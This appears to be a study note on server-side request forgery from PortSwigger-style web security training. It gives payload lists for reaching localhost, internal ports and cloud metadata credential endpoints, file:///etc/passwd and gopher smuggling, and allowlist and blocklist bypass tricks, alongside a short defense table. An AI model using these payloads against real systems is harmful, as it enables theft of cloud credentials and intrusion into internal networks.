# 🛰️ Server-Side Request Forgery (SSRF)
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** The server fetches a URL you can influence (webhooks, image/URL loaders, PDF generators, imports).
>
> **FLOW:** FIND URL FETCH → POINT INTERNAL → HIT METADATA/ADMIN → BYPASS FILTERS → PIVOT
>
> **PRIMARY CHECKS:** `http://127.0.0.1/` · `http://169.254.169.254/` · redirect & encoding bypasses
>
> **GOAL:** Reach internal services, cloud metadata (creds!), and ports the server can see but you can't.

---

## 🎯 OBJECTIVE

Turn the server into your proxy. Anywhere the app fetches a URL, aim it at **localhost**, **internal IPs**, or **cloud metadata** to reach things the perimeter hides. In cloud, SSRF to the metadata endpoint often yields **IAM credentials** — the single highest-impact SSRF outcome.

---

# 🔎 01 — DETECTION

> [!CHECK]
> Find any parameter that is (or contains) a URL/host: `url=`, `image=`, `feed=`, `webhook=`, `callback=`, `dest=`, XML/SVG, PDF importers. Point it at a Collaborator host — a server-side hit confirms SSRF even when nothing renders.

---

# 💥 02 — EXPLOITATION

## Core targets
```text
http://127.0.0.1/            http://localhost/admin
http://127.0.0.1:6379/       (internal Redis, etc. — port scan via responses/timing)
http://169.254.169.254/latest/meta-data/                 # AWS IMDSv1
http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>   # AWS creds!
http://metadata.google.internal/computeMetadata/v1/      # GCP (needs header)
http://169.254.169.254/metadata/instance?api-version=2021-02-01           # Azure
file:///etc/passwd           gopher://127.0.0.1:6379/_...               # protocol smuggling
```

## Filter / allowlist bypasses
```text
# Localhost variants
http://127.0.0.1  http://127.1  http://0.0.0.0  http://[::1]  http://localhost
http://2130706433        (decimal)   http://0x7f000001 (hex)   http://017700000001 (octal)

# Allowlist (must contain target.com) bypasses
http://expected.com@127.0.0.1/        http://127.0.0.1#expected.com
http://expected.com.evil.com/

# Blocklist bypasses via redirect / DNS
http://your-server/redirect → 302 → http://169.254.169.254/...
DNS rebinding (TOCTOU) to flip a validated host to an internal IP
```

## Blind SSRF
> [!WHEN]
> No response returned. Confirm via Collaborator DNS/HTTP, then enumerate internal hosts/ports by **response timing / error differences**.

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> You retrieve internal-only content (admin page, metadata), the metadata endpoint returns IAM credentials, or your Collaborator logs the server-originated request for a blind case.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| Allowlist destinations | Exact hosts/schemes; reject by default |
| Block internal ranges | 127/8, 169.254/16, 10/8, 172.16/12, 192.168/16, `::1` |
| Resolve-then-validate (anti-rebind) | Validate the *resolved IP*, pin it for the request |
| Disable unused schemes | No `file://`, `gopher://`, `dict://` |
| IMDSv2 / metadata hop limit | Require signed tokens for cloud metadata |

---

# ⚡ 05 — QUICK REFERENCE

| Goal | Payload |
|---|---|
| Localhost | `http://127.0.0.1/` · `http://127.1` · `http://[::1]` |
| AWS creds | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` |
| Encoding | `http://2130706433/` (decimal) |
| Allowlist bypass | `http://target.com@127.0.0.1` · `#target.com` |
| Blocklist bypass | open redirect → internal; DNS rebinding |
| Blind | Collaborator DNS/HTTP hit |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **SSRF's crown jewel is cloud metadata → IAM credentials.** Always try `169.254.169.254` first in cloud. When the host is validated, defeat it with alt-localhost notations, decimal/hex IPs, `@`/`#` allowlist tricks, or an **open redirect / DNS rebinding** to turn a trusted host into an internal one. No response = blind: confirm with Collaborator, then map internals by timing.

---

# 🧰 OPERATOR ARSENAL

### Localhost / internal bypass bank
```text
http://127.0.0.1  http://127.1  http://0  http://0.0.0.0  http://[::1]  http://localhost
http://2130706433  http://0x7f000001  http://017700000001         (int/hex/octal)
http://127.0.0.1.nip.io   http://localtest.me                       (DNS→127.0.0.1)
http://target.com@127.0.0.1    http://127.0.0.1#target.com          (allowlist bypass)
http://[0:0:0:0:0:ffff:127.0.0.1]                                   (ipv6-mapped)
```
### Cloud metadata (try first in cloud)
```text
AWS  : http://169.254.169.254/latest/meta-data/iam/security-credentials/
       (IMDSv2) needs token: PUT /latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 60'
GCP  : http://metadata.google.internal/computeMetadata/v1/   (Header: Metadata-Flavor: Google)
Azure: http://169.254.169.254/metadata/instance?api-version=2021-02-01  (Header: Metadata: true)
```
### Blind SSRF + redirect chain
```bash
# host a 302 to the internal target (blocklist bypass)
python3 -c "import http.server,os;..."   # or use your redirector → http://169.254.169.254/...
# confirm blind via Collaborator; map internal ports by response time
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Found every server-side URL fetch (params, headers, XML/SVG, PDF, webhooks)
> - [ ] Cloud metadata attempted (IAM creds)
> - [ ] Allowlist bypassed (alt-IP notation, `@`/`#`, DNS tricks)
> - [ ] Blocklist bypassed (open redirect / DNS rebinding)
> - [ ] Blind confirmed via Collaborator; internal ports mapped

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
